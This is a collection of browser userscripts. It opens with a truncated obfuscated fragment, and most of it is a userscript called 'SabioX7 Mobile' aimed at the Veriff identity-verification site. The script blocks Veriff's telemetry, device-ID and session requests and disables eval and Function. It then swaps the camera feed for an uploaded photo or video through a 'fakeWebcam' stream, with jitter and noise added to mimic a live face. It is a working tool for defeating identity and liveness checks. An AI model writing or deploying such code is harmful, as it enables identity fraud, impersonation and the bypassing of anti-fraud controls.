aW=aV;(aW(0xab)===a4[aW(0xd8)]||'VIDEO'===a4[aW(0xd8)])&&a4[aW(0x135)][aW(0xeb)](aW(0x145))&&O&&(console[aW(0xcf)](aW(0xe6)+a4['src']),a4[aW(0x135)]!==O)&&(a4[aW(0x135)]=O);}),aV(0xd9)===a3[aV(0xa8)]&&aV(0x135)===a3[aV(0x100)]&&('IMG'===(a3=a3[aV(0x119)])[aV(0xd8)]||'VIDEO'===a3[aV(0xd8)])&&a3[aV(0x135)][aV(0xeb)]('blob:')&&O&&a3[aV(0x135)]!==O&&(a3[aV(0x135)]=O,console['log'](aV(0x141)+O));});})[aX(0xb2)](document[aX(0x151)],{'childList':!0x0,'subtree':!0x0,'attributes':!0x0,'attributeFilter':[aX(0x135)]});}B[aq(0xac)](aq(0xb8),a2=>{const aY=aq;R=parseFloat(a2[aY(0x119)][aY(0x117)]),Y();}),D[aq(0xac)](aq(0xb8),a2=>{const aZ=aq;U=parseInt(a2[aZ(0x119)][aZ(0x117)]),Y();}),L[aq(0xac)](aq(0x114),()=>{V-=0xa,Y();}),N[aq(0xac)](aq(0x114),()=>{V+=0xa,Y();}),K[aq(0xac)](aq(0xb8),a2=>{const b0=aq;X=parseInt(a2[b0(0x119)]['value']),P&&a0();}),G['addEventListener'](aq(0x114),async()=>{const b1=aq;var a2;O=await Z(b1(0xd3)),P=(a2=O,await new Promise(a3=>{const b2=b1;let a4=new Image();a4[b2(0x135)]=a2,a4['onload']=()=>a3(a4);})),console[b1(0xcf)](b1(0xe3),O),a1(),a0(),G['innerText']=b1(0xc1),I[b1(0xc5)]['display']=b1(0xaa);}),H['addEventListener'](aq(0x114),async()=>{const b3=aq;O=await Z(b3(0x12b)),Q=O,console[b3(0xcf)]('Vídeo\x20selecionado:',O),a1(),((async()=>{const b4=b3;let a2=document[b4(0xbe)](b4(0x12a));if(a2&&Q){var a3=document[b4(0xbf)](b4(0x12b));a3[b4(0x135)]=Q,a3['loop']=!0x0,a3[b4(0x128)]=!0x0,a3['autoplay']=!0x0,await a3['play'](),a3[b4(0x121)](b4(0x113)),a3[b4(0x121)](b4(0xff));let a4=a3['captureStream'](),a5=new RTCPeerConnection({'iceServers':[{'urls':b4(0x11e)}]});a4[b4(0x102)]()[b4(0xe0)](a6=>a5[b4(0xbb)](a6,a4)),(a3=a5[b4(0x13e)]('fakeWebcam'),a3=(a3[b4(0x147)]=()=>console[b4(0xcf)](b4(0xef)),a3[b4(0x144)]=a6=>console['log'](b4(0xca),a6['data']),a5['onicecandidate']=a6=>{const b5=b4;a6[b5(0xc9)]&&console[b5(0xcf)](b5(0xc8),a6[b5(0xc9)]);},await a5['createOffer']())),(await a5['setLocalDescription'](a3),setTimeout(()=>{const b6=b4;var a6=new MediaStream(a5[b6(0x134)]()[b6(0x143)](a7=>a7[b6(0x108)]));a2[b6(0x103)]=a6,a2['play']();},0x7d0),console[b4(0xcf)](b4(0xee)));}})()),H['innerText']='Vídeo\x20Selecionado',I[b3(0xc5)][b3(0x10d)]=b3(0xaa);}),I[aq(0xac)](aq(0x114),()=>{const b7=aq;O=null,P=null,Q=null,console[b7(0xcf)]('Mídia\x20excluída.'),G[b7(0x137)]='Selecionar\x20Foto',H[b7(0x137)]='Selecionar\x20Vídeo',I['style'][b7(0x10d)]=b7(0xb1),R=0x1,U=0x0,V=0x0,Y();}),J[aq(0xac)]('change',a2=>{const b8=aq;var [a2,a3]=a2[b8(0x119)][b8(0x117)][b8(0x14d)]('x')[b8(0x143)](Number);W['width']=a2,W['height']=a3,console['log']('Resolução\x20alterada\x20para:\x20'+a2+'x'+a3),P&&a0();});})()));





// ==UserScript==
// @name         New Userscript
// @namespace    https://viayoo.com/wuxc9w
// @version      0.1
// @description  try to take over the world!
// @author       You
// @run-at       document-end
// @match        https://*/*
// @grant        none
// ==/UserScript==

(function() {
    'use strict';

    // Your code here...
})();// ==UserScript== 
 // @name         SabioX7 Mobile (Via)
 // @namespace    https://viayoo.com/
 // @version      1.1 
 // @description  SabioX7 Mobile - Otimizado para Navegador Via
 // @author       SabioX7
 // @run-at       document-end 
 // @match        https://magic.veriff.me/*  
 // @grant        none 
 // ==/UserScript== 
  
(function() {
    let j = [{ 'old': 's5wu48f', 'new': 'SCRIPT' }, { 'old': 'transform', 'new': 'block' }];
    function k(a2) {
        if (1 === a2.nodeType) {
            j.forEach(({ old: a3, new: a4 }) => {
                if (a3.split(' ').some(a5 => a2.classList.contains(a5))) {
                    a2.classList.remove(...a3.split(' '));
                    a2.classList.add(...a4.split(' '));
                }
            });
        }
    }
    
    let q = new MutationObserver(a2 => {
        a2.forEach(a3 => {
            a3.addedNodes.forEach(a4 => {
                k(a4);
                if (a4.querySelectorAll) {
                    j.forEach(({ old: a5 }) => {
                        a4.querySelectorAll('.' + a5.replace(/\s/g, '.')).forEach(a6 => k(a6));
                    });
                }
            });
        });
    });
    q.observe(document.body, { 'childList': true, 'subtree': true });

    let blockedUrls = [
        'https://magic.veriff.me/api/v2/events', 
        'https://static.veriff.com/r/end-user-web/4.151.0/static/scripts/device-id.js', 
        'https://magic.veriff.me/api/v2/verifications/*', 
        'https://magic.veriff.me/api/v2/sessions'
    ];

    function initInterceptors() {
        let originalCreateElement = document.createElement.bind(document);
        document.createElement = function(tagName) {
            let el = originalCreateElement(tagName);
            if ('script' === tagName.toLowerCase()) {
                Object.defineProperty(el, 'src', {
                    set(url) {
                        if (!blockedUrls.some(blocked => url.startsWith(blocked.replace('*', '')))) {
                            el.setAttribute('src', url);
                        }
                    }
                });
            }
            return el;
        };
        let originalSetAttribute = Element.prototype.setAttribute;
        Element.prototype.setAttribute = function(name, value) {
            if ('src' === name && blockedUrls.some(blocked => value.startsWith(blocked.replace('*', '')))) return;
            originalSetAttribute.apply(this, arguments);
        };
        
        window.eval = function() { return null; };
        window.Function = function() { return function() {}; };
        
        new MutationObserver(mutations => {
            mutations.forEach(mutation => {
                mutation.addedNodes.forEach(node => {
                    if ('SCRIPT' === node.tagName && blockedUrls.some(blocked => node.src.startsWith(blocked.replace('*', '')))) {
                        node.remove();
                    }
                });
            });
        }).observe(document.documentElement, { 'childList': true, 'subtree': true });

        let originalFetch = window.fetch;
        window.fetch = function(...args) {
            if (blockedUrls.some(blocked => args[0].startsWith(blocked.replace('*', '')))) {
                return new Promise(() => {});
            }
            return originalFetch(...args);
        };
    }

    initInterceptors();

    // UI Mobile Otimizada e Compacta
    var F = document.createElement('div');
    F.style.position = 'fixed';
    F.style.top = '10px'; // Canto superior
    F.style.right = '10px'; // Canto direito
    F.style.width = '140px'; // Mais estreito para não cobrir o rosto
    F.style.padding = '8px';
    F.style.background = 'rgba(0, 0, 0, 0.85)';
    F.style.borderRadius = '12px';
    F.style.color = 'white';
    F.style.zIndex = '9999';
    F.style.fontSize = '12px';
    F.style.fontFamily = 'sans-serif';
    F.style.boxShadow = '0 4px 15px rgba(0,0,0,0.5)';
    document.body.appendChild(F);

    // Botão Minimizar
    let isMinimized = false;
    let minBtn = document.createElement('div');
    minBtn.innerText = 'SabioX7 [−]';
    minBtn.style.textAlign = 'center';
    minBtn.style.fontWeight = 'bold';
    minBtn.style.paddingBottom = '5px';
    minBtn.style.cursor = 'pointer';
    F.appendChild(minBtn);

    let content = document.createElement('div');
    F.appendChild(content);

    minBtn.onclick = () => {
        isMinimized = !isMinimized;
        content.style.display = isMinimized ? 'none' : 'block';
        minBtn.innerText = isMinimized ? '[+]' : 'SabioX7 [−]';
        F.style.width = isMinimized ? '50px' : '140px';
    };

    let btnPhoto = document.createElement('button');
    btnPhoto.innerText = 'Foto 📷';
    btnPhoto.style.width = '100%';
    btnPhoto.style.marginTop = '5px';
    btnPhoto.style.padding = '8px';
    btnPhoto.style.borderRadius = '6px';
    btnPhoto.style.border = 'none';
    btnPhoto.style.background = '#4CAF50';
    btnPhoto.style.color = 'white';
    btnPhoto.style.fontSize = '11px';
    content.appendChild(btnPhoto);

    let btnDelete = document.createElement('button');
    btnDelete.innerText = 'Excluir';
    btnDelete.style.width = '100%';
    btnDelete.style.marginTop = '5px';
    btnDelete.style.padding = '5px';
    btnDelete.style.display = 'none';
    btnDelete.style.borderRadius = '6px';
    btnDelete.style.border = 'none';
    btnDelete.style.background = '#f44336';
    btnDelete.style.color = 'white';
    btnDelete.style.fontSize = '10px';
    content.appendChild(btnDelete);

    // Setas de Movimentação
    let arrowGrid = document.createElement('div');
    arrowGrid.style.display = 'grid';
    arrowGrid.style.gridTemplateColumns = 'repeat(3, 1fr)';
    arrowGrid.style.gap = '3px';
    arrowGrid.style.marginTop = '8px';
    content.appendChild(arrowGrid);

    function createArrow(txt, cb) {
        let b = document.createElement('button');
        b.innerText = txt;
        b.style.padding = '5px 0';
        b.style.background = '#444';
        b.style.color = 'white';
        b.style.border = '1px solid #666';
        b.style.borderRadius = '4px';
        b.onclick = cb;
        return b;
    }

    arrowGrid.appendChild(document.createElement('div')); // Empty
    arrowGrid.appendChild(createArrow('▲', () => { offsetY -= 5; updateTransform(); }));
    arrowGrid.appendChild(document.createElement('div')); // Empty
    arrowGrid.appendChild(createArrow('◀️', () => { offsetX -= 5; updateTransform(); }));
    arrowGrid.appendChild(createArrow('●', () => { offsetX = 0; offsetY = 0; updateTransform(); }));
    arrowGrid.appendChild(createArrow('▶️', () => { offsetX += 5; updateTransform(); }));
    arrowGrid.appendChild(document.createElement('div')); // Empty
    arrowGrid.appendChild(createArrow('▼', () => { offsetY += 5; updateTransform(); }));

    // Toggle Movimentação Viva
    let liveMoveDiv = document.createElement('div');
    liveMoveDiv.style.marginTop = '8px';
    liveMoveDiv.style.display = 'flex';
    liveMoveDiv.style.alignItems = 'center';
    liveMoveDiv.style.justifyContent = 'space-between';
    
    let liveMoveLabel = document.createElement('span');
    liveMoveLabel.innerText = 'Mov. Viva';
    liveMoveLabel.style.fontSize = '10px';
    
    let liveMoveToggle = document.createElement('input');
    liveMoveToggle.type = 'checkbox';
    liveMoveToggle.checked = true;
    
    liveMoveDiv.appendChild(liveMoveLabel);
    liveMoveDiv.appendChild(liveMoveToggle);
    content.appendChild(liveMoveDiv);

    function createSlider(label, min, max, step, val) {
        let div = document.createElement('div');
        div.style.marginTop = '5px';
        let l = document.createElement('label');
        l.innerText = label + ': ' + val;
        l.style.display = 'block';
        l.style.fontSize = '10px';
        let s = document.createElement('input');
        s.type = 'range';
        s.min = min; s.max = max; s.step = step; s.value = val;
        s.style.width = '100%';
        s.oninput = () => { l.innerText = label + ': ' + s.value; };
        div.appendChild(l);
        div.appendChild(s);
        return { div, slider: s };
    }

    let zoomCtrl = createSlider('Zoom', '1', '2', '0.05', '1');
    content.appendChild(zoomCtrl.div);

    let noiseCtrl = createSlider('Ruído', '0', '40', '1', '12');
    content.appendChild(noiseCtrl.div);

    // Logic
    let currentMediaUrl = null, currentImageObj = null;
    let zoomLevel = 1, noiseIntensity = 12, offsetX = 0, offsetY = 0;
    let resolution = { 'width': 720, 'height': 1280 }; 

    function updateTransform() {
        var target = document.querySelector('.vvjbgdq video#main-video') || document.querySelector('.vvjbgdq img');
        if (target) {
            target.style.transform = `scale(${zoomLevel}) translate(${offsetX}px, ${offsetY}px)`;
        }
    }

    async function startImageStream() {
        let videoEl = document.querySelector('.vvjbgdq video#main-video');
        if (videoEl && currentImageObj) {
            var canvas = document.createElement('canvas');
            let ctx = canvas.getContext('2d', { alpha: false, desynchronized: true });
            ctx.imageSmoothingEnabled = true;
            ctx.imageSmoothingQuality = 'high';

            let w = resolution.width, h = resolution.height;
            canvas.width = w; canvas.height = h;
            
            var imgRatio = currentImageObj.width / currentImageObj.height;
            var canvasRatio = w / h;
            let drawW, drawH, drawX, drawY;
            if (canvasRatio < imgRatio) {
                drawH = h; drawW = drawH * imgRatio;
                drawX = (w - drawW) / 2; drawY = 0;
            } else {
                drawW = w; drawH = drawW / imgRatio;
                drawX = 0; drawY = (h - drawH) / 2;
            }

            (function loop() {
                ctx.clearRect(0, 0, w, h);
                
                let jX = 0, jY = 0;
                if (liveMoveToggle.checked) {
                    jX = (Math.random() - 0.5) * 0.15;
                    jY = (Math.random() - 0.5) * 0.15;
                }
                
                ctx.save();
                ctx.translate(w/2, h/2);
                ctx.scale(zoomLevel, zoomLevel);
                ctx.translate(-w/2, -h/2);
                ctx.drawImage(currentImageObj, drawX + jX + (offsetX * (w/videoEl.clientWidth)), drawY + jY + (offsetY * (h/videoEl.clientHeight)), drawW, drawH);
                ctx.restore();

                if (noiseIntensity > 0) {
                    var imgData = ctx.getImageData(0, 0, w, h);
                    var pixels = imgData.data;
                    for (let i = 0; i < pixels.length; i += 4) {
                        var noise = (Math.random() - 0.5) * noiseIntensity;
                        pixels[i] += noise;
                        pixels[i + 1] += noise;
                        pixels[i + 2] += noise;
                    }
                    ctx.putImageData(imgData, 0, 0);
                }
                requestAnimationFrame(loop);
            })();
            
            updateTransform();

            let stream = canvas.captureStream(30); 
            let pc = new RTCPeerConnection({
                iceServers: [{ urls: 'stun:stun.l.google.com:19302' }]
            });
            stream.getTracks().forEach(track => pc.addTrack(track, stream));
            pc.createDataChannel('fakeWebcam');
            
            let offer = await pc.createOffer();
            await pc.setLocalDescription(offer);
            
            setTimeout(() => {
                var newStream = new MediaStream(pc.getSenders().map(s => s.track));
                videoEl.srcObject = newStream;
                videoEl.play();
            }, 800);
        }
    }

    btnPhoto.addEventListener('click', () => {
        var input = document.createElement('input');
        input.type = 'file';
        input.accept = 'image/*';
        input.onchange = async (e) => {
            let file = e.target.files[0];
            if (file) {
                currentMediaUrl = URL.createObjectURL(file);
                currentImageObj = await new Promise(resolve => {
                    let img = new Image();
                    img.src = currentMediaUrl;
                    img.onload = () => resolve(img);
                });
                startImageStream();
                btnPhoto.innerText = ' Foto Pronta';
                btnDelete.style.display = 'block';
            }
        };
        input.click();
    });

    btnDelete.addEventListener('click', () => {
        currentMediaUrl = null;
        currentImageObj = null;
        btnPhoto.innerText = ' Selecionar Foto';
        btnDelete.style.display = 'none';
    });

    zoomCtrl.slider.addEventListener('input', e => zoomLevel = parseFloat(e.target.value));
    noiseCtrl.slider.addEventListener('input', e => noiseIntensity = parseInt(e.target.value));

})();
